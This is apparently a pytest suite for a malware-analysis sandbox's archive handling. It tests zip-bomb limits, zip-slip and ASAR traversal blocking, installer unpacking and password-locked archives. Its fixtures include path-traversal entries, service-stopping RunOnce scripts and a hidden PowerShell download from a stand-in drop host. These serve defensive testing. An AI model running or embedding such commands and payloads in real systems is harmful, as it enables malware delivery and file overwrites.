"""Archive handling: multi-part detection (A3) and unpack size limits (A8)."""
import shutil
import subprocess
import zipfile
from pathlib import Path

import pytest

import pipeline
import sandbox_manager as sbm
from conftest import SYSTEM32, bare_job, windows_only

VOLUMES = {
    "a.part1.rar": False, "a.part01.rar": False, "a.part001.rar": False, "a.part2.rar": True, "a.part10.rar": True,
    "a.rar": False, "a.r00": True, "a.r12": True, "a.001": False, "a.002": True, "a.010": True,
    "setup.2024": False, "app-1.2.10": False, "photo.7z": False, "x.exe": False, "A.PART02.RAR": True,
}


@pytest.mark.parametrize("name,later", VOLUMES.items())
def test_is_later_volume(name, later):
    assert pipeline.is_later_volume(name) is later


def test_manual_later_volume_is_refused(tmp_path, run_job):
    part = tmp_path / "Program.part2.rar"
    part.write_bytes(b"Rar!")
    job = run_job(part)
    assert job.state["status"] == "error"
    assert "ara parçası" in job.state["stages"]["extract"]["msg"]


def test_archive_set_size_sums_all_volumes(tmp_path):
    for i, size in ((1, 100), (2, 50), (3, 25)):
        (tmp_path / f"big.part{i}.rar").write_bytes(b"x" * size)
    (tmp_path / "other.part1.rar").write_bytes(b"x" * 999)
    assert pipeline._archive_set_size(tmp_path / "big.part1.rar") == 175
    (tmp_path / "s.001").write_bytes(b"x" * 10)
    (tmp_path / "s.002").write_bytes(b"x" * 5)
    assert pipeline._archive_set_size(tmp_path / "s.001") == 15


def test_zip_bomb_ratio_is_refused(tmp_path):
    job = bare_job(tmp_path)
    small = tmp_path / "bomb.zip"
    small.write_bytes(b"x" * 1024 * 1024)                         # 1 MB that claims to unpack to 2 GB
    with pytest.raises(pipeline.PipelineError, match="zip bombası"):
        pipeline._check_unpacked_size(job, 2 * 1024 ** 3, small)


def test_unpack_larger_than_free_space_is_refused(tmp_path, monkeypatch):
    job = bare_job(tmp_path)
    arc = tmp_path / "big.7z"
    arc.write_bytes(b"x" * 4 * 1024 * 1024)                       # 4 MB -> 2 GB is 512x: not a bomb, just big

    class Usage:
        free = 3 * 1024 ** 3
    monkeypatch.setattr(pipeline.shutil, "disk_usage", lambda p: Usage)
    with pytest.raises(pipeline.PipelineError, match="boş alan"):
        pipeline._check_unpacked_size(job, 2 * 1024 ** 3, arc)    # 2 GB + 2 GB reserve > 3 GB free
    pipeline._check_unpacked_size(job, 500 * 1024 ** 2, arc)       # fits


def test_normal_zip_is_extracted(tmp_path, run_job):
    z = tmp_path / "ok.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("readme.txt", "hi")
        zf.writestr("sub/tool.bat", "@echo off")
    job = run_job(z)
    assert job.state["stages"]["extract"]["status"] == "done"
    assert job.state["inventory"]["files"] == 2


def test_zip_without_7zip_rejects_path_escape(tmp_path, run_job, monkeypatch):
    monkeypatch.setattr(sbm, "seven_zip_path", lambda: "")
    z = tmp_path / "evil.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("ok.txt", "x")
        zf.writestr("../../escape.txt", "x")
    job = run_job(z)
    assert job.state["status"] == "error"
    assert "klasör dışına" in job.state["stages"]["extract"]["msg"]
    assert not (job.case_dir.parent / "escape.txt").exists()


def test_zip_without_7zip_still_works(tmp_path, run_job, monkeypatch):
    monkeypatch.setattr(sbm, "seven_zip_path", lambda: "")
    z = tmp_path / "plain.zip"
    with zipfile.ZipFile(z, "w") as zf:
        zf.writestr("ok.txt", "x")
    job = run_job(z)
    assert job.state["stages"]["extract"]["status"] == "done"


def test_broad_folder_is_refused(run_job, tmp_path):
    from pathlib import Path
    job = run_job(Path.home())
    assert job.state["status"] == "error"
    assert "çok geniş" in job.state["stages"]["extract"]["msg"]


@pytest.mark.skipif(not sbm.seven_zip_path(), reason="7-Zip not installed")
def test_archive_password_is_never_persisted(tmp_path, run_job):
    src = tmp_path / "src"
    src.mkdir()
    (src / "a.txt").write_text("x")
    arc = tmp_path / "secret.7z"
    subprocess.run([sbm.seven_zip_path(), "a", "-pGizliSifre99", "-mhe=on", str(arc), str(src / "*")],
                   capture_output=True, check=True)
    job = run_job(arc, password="GizliSifre99")
    assert job.state["stages"]["extract"]["status"] == "done"
    on_disk = (job.case_dir / "state.json").read_text(encoding="utf-8")
    assert "GizliSifre99" not in on_disk
    assert "GizliSifre99" not in str(job.snapshot())
    assert job.state["options"]["has_password"] is True


@pytest.mark.skipif(not sbm.seven_zip_path(), reason="7-Zip not installed")
def test_wrong_archive_password_is_reported(tmp_path, run_job):
    src = tmp_path / "src"
    src.mkdir()
    (src / "a.txt").write_text("x")
    arc = tmp_path / "secret.7z"
    subprocess.run([sbm.seven_zip_path(), "a", "-pRight", "-mhe=on", str(arc), str(src / "*")], capture_output=True, check=True)
    job = run_job(arc, password="Wrong")
    assert job.state["status"] == "error"
    assert "şifre" in job.state["stages"]["extract"]["msg"].lower()


@windows_only
@pytest.mark.skipif(not sbm.seven_zip_path(), reason="7-Zip not installed")
def test_sfx_installer_is_unpacked_for_static_and_inventory(tmp_path, run_job, unsigned_exe):
    sz = sbm.seven_zip_path()
    # Create an inner suspicious DLL wrapped inside an EXE overlay (simulates SFX / NSIS installer)
    inner_dir = tmp_path / "inner"
    inner_dir.mkdir()
    unsigned_exe(inner_dir / "amtlib.dll")
    payload_zip = tmp_path / "payload.zip"
    subprocess.run([sz, "a", str(payload_zip), str(inner_dir / "amtlib.dll")], capture_output=True, check=True)

    sfx_exe = tmp_path / "setup_sfx.exe"
    sfx_exe.write_bytes((SYSTEM32 / "whoami.exe").read_bytes() + payload_zip.read_bytes())

    job = run_job(sfx_exe)
    assert job.state["stages"]["extract"]["status"] == "done"
    assert "kurulum içi" in job.state["stages"]["extract"]["msg"]
    # Input folder still has only the single setup executable for Sandbox execution
    input_files = [p.name for p in job.input_dir.rglob("*") if p.is_file()]
    assert input_files == ["setup_sfx.exe"]
    # Inventory & static analysis include the unpacked inner DLL
    rels = [r["rel"] for r in job.state["static"]]
    assert any("[paket içi]" in r and r.endswith("amtlib.dll") for r in rels)


@windows_only
@pytest.mark.skipif(not sbm.seven_zip_path(), reason="7-Zip not installed")
def test_plain_pe_is_not_unpacked_as_installer(tmp_path, run_job):
    plain = tmp_path / "plain_tool.exe"
    shutil.copy2(SYSTEM32 / "whoami.exe", plain)
    job = run_job(plain)
    assert job.state["stages"]["extract"]["status"] == "done"
    assert not job.unpacked_dir.exists()
    assert job.state["inventory"]["files"] == 1


def test_unpack_asar_extracts_safe_files_and_blocks_traversal(tmp_path):
    import json
    import struct
    good_bytes = b"console.log('hello electron');"
    evil_bytes = b"evil!"
    manifest = {
        "files": {
            "app": {"files": {"main.js": {"offset": "0", "size": len(good_bytes)}}},
            "..": {"files": {"..": {"files": {"evil.js": {"offset": str(len(good_bytes)), "size": len(evil_bytes)}}}}},
        }
    }
    mbytes = json.dumps(manifest).encode("utf-8")
    hdr = struct.pack("<IIII", 4, 8 + len(mbytes), 4 + len(mbytes), len(mbytes))
    asar = tmp_path / "app.asar"
    asar.write_bytes(hdr + mbytes + good_bytes + evil_bytes)

    dest = tmp_path / "out"
    count = pipeline._unpack_asar(asar, dest)
    assert count == 1
    assert (dest / "app" / "main.js").read_bytes() == good_bytes
    assert not (tmp_path / "evil.js").exists()


def test_analyzer_scan_path_blocks_zip_slip(tmp_path):
    import analyzer
    bad_zip = tmp_path / "slip.zip"
    with zipfile.ZipFile(bad_zip, "w") as zf:
        zf.writestr("../../outside.exe", b"MZ")
    with pytest.raises(ValueError, match="güvenli olmayan yol"):
        analyzer.scan_path(str(bad_zip))


def test_folder_with_small_nested_archive_unpacks_to_unpacked_dir_only(tmp_path, run_job):
    pkg = tmp_path / "InstallFolder"
    pkg.mkdir()
    (pkg / "readme.txt").write_text("info", encoding="utf-8")
    nested = pkg / "AdobeUnlicensedPopupBlocker.zip"
    with zipfile.ZipFile(nested, "w") as zf:
        zf.writestr("blocker/RunOnce.cmd", "@echo off\nsc stop AGMService\n")
        zf.writestr("blocker/install.pimx", "<Installer/>")

    before_names = sorted(p.name for p in pkg.iterdir())
    job = run_job(pkg)
    assert job.state["stages"]["extract"]["status"] == "done"
    # Never write inside the user's source folder
    assert sorted(p.name for p in pkg.iterdir()) == before_names
    assert job.unpacked_dir.is_dir()
    extracted_names = {p.name for p in job.unpacked_dir.rglob("*") if p.is_file()}
    assert "RunOnce.cmd" in extracted_names
    assert "install.pimx" in extracted_names


def test_large_nested_archive_selective_unpack_and_scoring(tmp_path, run_job, unsigned_exe):
    pkg = tmp_path / "PhotoshopFolder"
    pkg.mkdir()
    # Build a > 32 MB ZIP (ZIP_STORED) simulating a large ISO/Core archive with junk assets + high-signal payloads
    big_zip = pkg / "AdobePhotoshop27-Core_x64.zip"
    ps_exe = tmp_path / "Photoshop.exe"
    unsigned_exe(ps_exe)
    with zipfile.ZipFile(big_zip, "w", compression=zipfile.ZIP_STORED) as zf:
        zf.writestr("Adobe/CameraRawProfile/CameraRawProfile.dat", b"\x00" * (33 * 1024 * 1024))
        zf.writestr("Adobe/Photoshop.exe", ps_exe.read_bytes())
        zf.writestr("Adobe/RunOnce.cmd", "@echo off\nsc delete AGSService\n")
        zf.writestr("Adobe/Patch_Photoshop.exe_.log", "Patching amtlib.dll")
        zf.writestr("Adobe/setup.pimx", "<pimx/>")
        zf.writestr("Adobe/ui/jquery.min.js", "/*! jQuery */")

    job = run_job(pkg)
    assert job.state["stages"]["extract"]["status"] == "done"
    extracted_names = {p.name for p in job.unpacked_dir.rglob("*") if p.is_file()}
    assert "Photoshop.exe" in extracted_names
    assert "RunOnce.cmd" in extracted_names
    assert "setup.pimx" in extracted_names
    assert "Patch_Photoshop.exe_.log" in extracted_names
    # Large non-executable junk & boilerplate JS are NOT extracted
    assert "CameraRawProfile.dat" not in extracted_names
    assert "jquery.min.js" not in extracted_names

    # Verify inventory config_flag, scoring, and A1 _uploadable privacy guard
    inv = pipeline._load_inventory(job)
    by_name = {pipeline.Path(r["rel"]).name: r for r in inv["files"]}
    assert by_name["setup.pimx"]["config_flag"] is True
    assert by_name["Patch_Photoshop.exe_.log"]["config_flag"] is True
    assert pipeline._candidate_score(by_name["setup.pimx"]) >= 45
    assert pipeline._uploadable(by_name["setup.pimx"], inv) is False
    assert pipeline._uploadable(by_name["Patch_Photoshop.exe_.log"], inv) is False
    assert pipeline._uploadable(by_name["Photoshop.exe"], inv) is True

    # Vendor JS down-ranking vs real EXE/script
    js_rec = {"rel": "ui/jquery.min.js", "size": 1000, "sha256": "a" * 64, "is_pe": False, "is_script": True,
              "is_doc": False, "config_flag": False, "spoof_flag": False, "name_flag": False, "sig": None, "missing": False}
    exe_rec = {"rel": "app/Photoshop.exe", "size": 1000, "sha256": "b" * 64, "is_pe": True, "is_script": False,
               "is_doc": False, "config_flag": False, "spoof_flag": False, "name_flag": False, "sig": None, "missing": False}
    assert pipeline._candidate_score(js_rec) < pipeline._candidate_score(exe_rec)


def test_select_large_archive_entries_caps_and_deprioritizes():
    entries = [{"clean": "assets/CameraRawProfile.zip", "list_path": "assets/CameraRawProfile.zip", "size": 200 * 1024 * 1024},
               {"clean": "products/Core_x64.zip", "list_path": "products/Core_x64.zip", "size": 200 * 1024 * 1024},
               {"clean": "runtime/node.exe", "list_path": "runtime/node.exe", "size": 70 * 1024 * 1024},
               {"clean": "Photoshop.exe", "list_path": "Photoshop.exe", "size": 5 * 1024 * 1024}]
    for i in range(45):
        entries.append({"clean": f"bin/tool_{i}.exe", "list_path": f"bin/tool_{i}.exe", "size": 1024})
    sel = pipeline._select_large_archive_entries(entries, depth=0, max_depth=2, free_bytes=20 * 1024 ** 3)
    names = [s["clean"] for s in sel]
    assert len(sel) == 40
    assert "products/Core_x64.zip" in names
    assert "assets/CameraRawProfile.zip" not in names
    assert "Photoshop.exe" in names
    assert "runtime/node.exe" not in names  # pushed out beyond top 40


def test_select_large_archive_manifests_never_starve_exes_or_large_core_archive():
    entries = [
        {"clean": f"Adobe 2026/packages/ACC64/Pkg{i}/Pkg{i}.pimx", "list_path": f"Adobe 2026/packages/ACC64/Pkg{i}/Pkg{i}.pimx", "size": 4096}
        for i in range(45)
    ] + [
        {"clean": f"Adobe 2026/products/PHSP/AdobePhotoshop27-fr_{i}_x64.zip", "list_path": f"Adobe 2026/products/PHSP/AdobePhotoshop27-fr_{i}_x64.zip", "size": 5 * 1024 * 1024}
        for i in range(25)
    ] + [
        {"clean": "Adobe 2026/products/PHSP/AdobePhotoshop27-en_US_x64.zip", "list_path": "Adobe 2026/products/PHSP/AdobePhotoshop27-en_US_x64.zip", "size": 5 * 1024 * 1024},
        {"clean": "Adobe 2026/products/PHSP/AdobePhotoshop27-SuperCafModels.zip", "list_path": "Adobe 2026/products/PHSP/AdobePhotoshop27-SuperCafModels.zip", "size": 680 * 1024 * 1024},
        {"clean": "Adobe 2026/Set-up.exe", "list_path": "Adobe 2026/Set-up.exe", "size": 7 * 1024 * 1024},
        {"clean": "autoplay.exe", "list_path": "autoplay.exe", "size": 2 * 1024 * 1024},
        {"clean": "Adobe 2026/products/UNPP/AdobeUnlicensedPopupBlocker.zip", "list_path": "Adobe 2026/products/UNPP/AdobeUnlicensedPopupBlocker.zip", "size": 4096},
        {"clean": "Adobe 2026/products/PHSP/AdobePhotoshop27-Core_x64.zip", "list_path": "Adobe 2026/products/PHSP/AdobePhotoshop27-Core_x64.zip", "size": int(2.87 * 1024 ** 3)},
    ]
    sel = pipeline._select_large_archive_entries(entries, depth=0, max_depth=2, free_bytes=20 * 1024 ** 3)
    names = [s["clean"] for s in sel]
    assert "Adobe 2026/Set-up.exe" in names
    assert "autoplay.exe" in names
    assert "Adobe 2026/products/UNPP/AdobeUnlicensedPopupBlocker.zip" in names
    assert "Adobe 2026/products/PHSP/AdobePhotoshop27-Core_x64.zip" in names
    assert "Adobe 2026/products/PHSP/AdobePhotoshop27-SuperCafModels.zip" not in names

    # Non-executable *.LICENSE.txt / .exv / .json matching NAME_RX must not enter tier_scripts or outrank EXEs/scripts
    core_entries = [
        {"clean": f"1/Application/UXP/dist/chunk_{i}.js.LICENSE.txt", "list_path": f"1/Application/UXP/dist/chunk_{i}.js.LICENSE.txt", "size": 2048}
        for i in range(45)
    ] + [
        {"clean": f"1/Application/Required/tools/patchTool-{i}.exv", "list_path": f"1/Application/Required/tools/patchTool-{i}.exv", "size": 1024}
        for i in range(10)
    ] + [
        {"clean": "1/Application/Photoshop.exe", "list_path": "1/Application/Photoshop.exe", "size": 200 * 1024 * 1024},
        {"clean": "1/Application/Patch_Photoshop.exe_.log", "list_path": "1/Application/Patch_Photoshop.exe_.log", "size": 122},
    ]
    core_sel = pipeline._select_large_archive_entries(core_entries, depth=1, max_depth=2, free_bytes=20 * 1024 ** 3)
    core_names = [s["clean"] for s in core_sel]
    assert "1/Application/Photoshop.exe" in core_names
    assert "1/Application/Patch_Photoshop.exe_.log" in core_names
    assert not any(n.endswith((".txt", ".exv")) for n in core_names)

    txt_rec = {"rel": "8530.js.LICENSE.txt", "size": 1000, "sha256": "a" * 64, "is_pe": False, "is_script": False,
               "is_doc": False, "config_flag": False, "spoof_flag": False, "name_flag": True, "sig": None, "missing": False}
    cmd_rec = {"rel": "RunOnce.cmd", "size": 600, "sha256": "b" * 64, "is_pe": False, "is_script": True,
               "is_doc": False, "config_flag": True, "spoof_flag": False, "name_flag": False, "sig": None, "missing": False}
    pe_rec = {"rel": "Set-up.exe", "size": 7000000, "sha256": "c" * 64, "is_pe": True, "is_script": False,
              "is_doc": False, "config_flag": False, "spoof_flag": False, "name_flag": False, "sig": {"status": "NotSigned"}, "missing": False}
    assert pipeline._candidate_score(txt_rec) < pipeline._candidate_score(pe_rec) < pipeline._candidate_score(cmd_rec)





# ---------------------------------------------------------------- disc image folder -> sandbox input
import zipfile as _zipfile  # noqa: E402

import sandbox_manager as _sbm  # noqa: E402
from conftest import bare_job as _bare_job  # noqa: E402


@pytest.mark.skipif(not _sbm.seven_zip_path(), reason="7-Zip needed")
def test_folder_with_only_an_image_gets_extracted_for_the_sandbox(tmp_path):
    src = tmp_path / "Photoshop.2026"
    src.mkdir()
    with _zipfile.ZipFile(src / "Adobe.Test.iso", "w") as zf:     # 7-Zip detects the format by content, not extension
        zf.writestr("Adobe 2026/Set-up.exe", b"MZ fake installer")
        zf.writestr("readme.txt", "x")
    for ext in ("md5", "sfv"):
        (src / f"Adobe.Test.{ext}").write_bytes(b"")
    job = _bare_job(tmp_path)
    job.state["input_path"] = str(src)
    root, note = pipeline._prepare_image_input(job)
    assert root != src and (root / "Adobe 2026" / "Set-up.exe").read_bytes() == b"MZ fake installer"
    assert "Adobe.Test.iso" in note
    assert (src / "Adobe.Test.iso").exists()                      # the user's folder is left untouched


def test_folder_with_a_runnable_file_is_used_as_is(tmp_path):
    src = tmp_path / "pkg"
    src.mkdir()
    (src / "setup.exe").write_bytes(b"MZ")
    (src / "extra.iso").write_bytes(b"not used")
    job = _bare_job(tmp_path)
    job.state["input_path"] = str(src)
    root, note = pipeline._prepare_image_input(job)
    assert root == src and note == ""


def test_real_installer_is_picked_before_the_disc_menu(tmp_path):
    src = tmp_path / "dvd"
    (src / "Adobe 2026").mkdir(parents=True)
    (src / "autoplay.exe").write_bytes(b"MZ menu")
    (src / "Adobe 2026" / "Set-up.exe").write_bytes(b"MZ installer")
    (src / "Adobe 2026" / "uninstall.exe").write_bytes(b"MZ")
    job = _bare_job(tmp_path)
    job.state["input_path"] = str(src)
    targets = pipeline.list_runnable_targets(job)
    assert targets[0] == str(Path("Adobe 2026") / "Set-up.exe")
    assert targets.index("autoplay.exe") < targets.index(str(Path("Adobe 2026") / "uninstall.exe"))
    ps = (Path(pipeline.__file__).parent / "sandbox" / "Inside-Sandbox.ps1").read_text(encoding="utf-8")
    assert "$InstallerRx = '(?i)^(set-?up|install)'" in ps and "$LauncherRx" in ps


def test_target_list_shows_the_extracted_image_contents(tmp_path):
    """Folder with only an .iso: after the first run extracted it, the target picker lists what is inside, with
    paths relative to the folder the sandbox gets."""
    src = tmp_path / "Photoshop.2026"
    src.mkdir()
    (src / "Adobe.Test.iso").write_bytes(b"iso")
    (src / "Adobe.Test.md5").write_bytes(b"")
    job = _bare_job(tmp_path)
    job.state["input_path"] = str(src)
    assert pipeline.list_runnable_targets(job) == []
    root = pipeline._image_root_for(job)
    (root / "Adobe 2026").mkdir(parents=True)
    (root / "autoplay.exe").write_bytes(b"MZ")
    (root / "Adobe 2026" / "Set-up.exe").write_bytes(b"MZ")
    assert pipeline.list_runnable_targets(job)[:2] == [str(Path("Adobe 2026") / "Set-up.exe"), "autoplay.exe"]


# ---------------------------------------------------------------- locked inner archives and refused installers
def _locked_zip(path: Path, name: str, content: bytes, password: str) -> Path:
    """A zip with the classic ZipCrypto cipher. zipfile can read such files but not write them."""
    import struct
    import zlib
    crc_table = []
    for i in range(256):
        for _ in range(8):
            i = (i >> 1) ^ (0xEDB88320 if i & 1 else 0)
        crc_table.append(i)

    def crc_step(crc, b):
        return (crc >> 8) ^ crc_table[(crc ^ b) & 0xFF]

    keys = [0x12345678, 0x23456789, 0x34567890]

    def update(b):
        keys[0] = crc_step(keys[0], b)
        keys[1] = ((keys[1] + (keys[0] & 0xFF)) * 134775813 + 1) & 0xFFFFFFFF
        keys[2] = crc_step(keys[2], keys[1] >> 24)

    for ch in password.encode():
        update(ch)
    crc = zlib.crc32(content)
    enc = bytearray()
    for b in bytes(11) + bytes([crc >> 24]) + content:
        t = (keys[2] | 2) & 0xFFFF
        enc.append(b ^ (((t * (t ^ 1)) >> 8) & 0xFF))
        update(b)
    n = name.encode()
    fields = (20, 1, 0, 0, 0x21, crc, len(enc), len(content), len(n), 0)
    local = b"PK\x03\x04" + struct.pack("<HHHHHIIIHH", *fields) + n
    central = b"PK\x01\x02" + struct.pack("<HHHHHHIIIHHHHHII", 20, *fields, 0, 0, 0, 0, 0) + n
    end = b"PK\x05\x06" + struct.pack("<HHHHIIH", 0, 0, 1, 1, len(central), len(local) + len(enc), 0)
    path.write_bytes(local + bytes(enc) + central + end)
    return path


SCRIPT = b"powershell -WindowStyle Hidden Invoke-WebRequest https://drop.example/a.exe\r\n"


def test_locked_zip_helper_is_a_real_zip(tmp_path):
    z = _locked_zip(tmp_path / "a.zip", "run.bat", SCRIPT, "2025")
    with zipfile.ZipFile(z) as zf:
        assert zf.read("run.bat", pwd=b"2025") == SCRIPT
    assert pipeline._archive_opens("", z, "") is False
    assert pipeline._archive_opens("", z, "wrong") is False
    assert pipeline._archive_opens("", z, "2025") is True


@pytest.mark.parametrize("hint", [("Password.txt", "Password: 2025\n"), ("pass 2025.txt", "read me"),
                                  ("oku.txt", "Arşiv şifresi = '2025'"), (None, None)])
def test_locked_inner_archive_is_opened_with_the_password_that_comes_along(tmp_path, run_job, monkeypatch, hint):
    monkeypatch.setattr(sbm, "seven_zip_path", lambda: "")
    folder = tmp_path / "Setup"
    folder.mkdir()
    _locked_zip(folder / "files.zip", "run.bat", SCRIPT, "2025" if hint[0] else "infected")
    if hint[0]:
        (folder / hint[0]).write_text(hint[1], encoding="utf-8")
    job = run_job(folder)
    assert job.state["not_unpacked"] == []
    assert any(s["rel"].endswith("run.bat") for s in job.state["static"])
    assert not any("2025" in line["msg"] for line in job.state["log"] if "şifre" in line["msg"])


def test_locked_inner_archive_that_cannot_be_opened_is_a_note(tmp_path, run_job, monkeypatch):
    monkeypatch.setattr(sbm, "seven_zip_path", lambda: "")
    folder = tmp_path / "Setup"
    folder.mkdir()
    _locked_zip(folder / "files.zip", "run.bat", SCRIPT, "k7-unknown")
    (folder / "readme.txt").write_text("This archive is password protected. Password required.")
    job = run_job(folder)
    assert job.state["not_unpacked"] == [{"name": "files.zip", "why": "locked"}]
    assert job.state["verdict"]["level"] == "yellow"
    assert any("files.zip" in n and "şifreli" in n for n in job.state["verdict"]["notes"])


def test_password_words_are_told_from_ordinary_text(tmp_path):
    job = bare_job(tmp_path)
    (tmp_path / "a.txt").write_text("Password protected archive. The password is hunter2.\npass 1234 | PW: \"x y\"\npassword required", encoding="utf-8")
    (tmp_path / "b.nfo").write_text("Parola → gizli_99", encoding="utf-8")
    got = pipeline._password_candidates(job, tmp_path)
    assert got[0] == "infected" and {"hunter2", "1234", "gizli_99"} <= set(got)
    assert not {"protected", "required"} & set(got)


def test_outer_zip_with_the_usual_password(tmp_path, run_job, monkeypatch):
    monkeypatch.setattr(sbm, "seven_zip_path", lambda: "")
    job = run_job(_locked_zip(tmp_path / "s.zip", "run.bat", SCRIPT, "infected"))
    assert job.state["stages"]["extract"]["status"] == "done"
    job = run_job(_locked_zip(tmp_path / "t.zip", "run.bat", SCRIPT, "else"))
    assert job.state["status"] == "error" and "şifre" in job.state["stages"]["extract"]["msg"].lower()


@pytest.mark.skipif(not sbm.seven_zip_path(), reason="7-Zip not installed")
@pytest.mark.parametrize("extra", [["-mhe=on"], []])
def test_locked_inner_7z_uses_the_password_file(tmp_path, run_job, extra):
    folder = tmp_path / "Setup"
    folder.mkdir()
    bat = tmp_path / "run.bat"
    bat.write_bytes(SCRIPT)
    subprocess.run([sbm.seven_zip_path(), "a", "-p2025", *extra, str(folder / "files.7z"), str(bat)], capture_output=True, check=True)
    job = run_job(folder)
    assert job.state["not_unpacked"] == [{"name": "files.7z", "why": "locked"}]
    (folder / "Password 2025.txt").write_text("")
    job = run_job(folder)
    assert job.state["not_unpacked"] == []
    assert any(s["rel"].endswith("run.bat") for s in job.state["static"])


def test_an_installer_that_unpacks_too_big_does_not_end_the_analysis(tmp_path, run_job, monkeypatch):
    def refuse(*a, **k):
        raise pipeline.PipelineError("çok büyük")
    monkeypatch.setattr(pipeline, "_unpack_one_installer", refuse)
    folder = tmp_path / "Setup"
    folder.mkdir()
    (folder / "setup.msi").write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"x" * 100)
    job = run_job(folder)
    assert job.state["status"] != "error"
    assert job.state["not_unpacked"] == [{"name": "setup.msi", "why": "too_big"}]
    assert any("setup.msi" in n for n in job.state["verdict"]["notes"])


def test_static_analysis_says_how_many_candidates_it_left_out(tmp_path, run_job, monkeypatch):
    monkeypatch.setattr(pipeline, "STATIC_MAX_FILES", 5)
    folder = tmp_path / "many"
    folder.mkdir()
    for i in range(8):
        (folder / f"s{i}.bat").write_text(f"echo {i}")
    job = run_job(folder)
    assert len(job.state["static"]) == 5
    assert job.state["static_left_out"] == {"files": 3, "programs": 0}
    assert "3 aday" in job.state["stages"]["static"]["msg"]
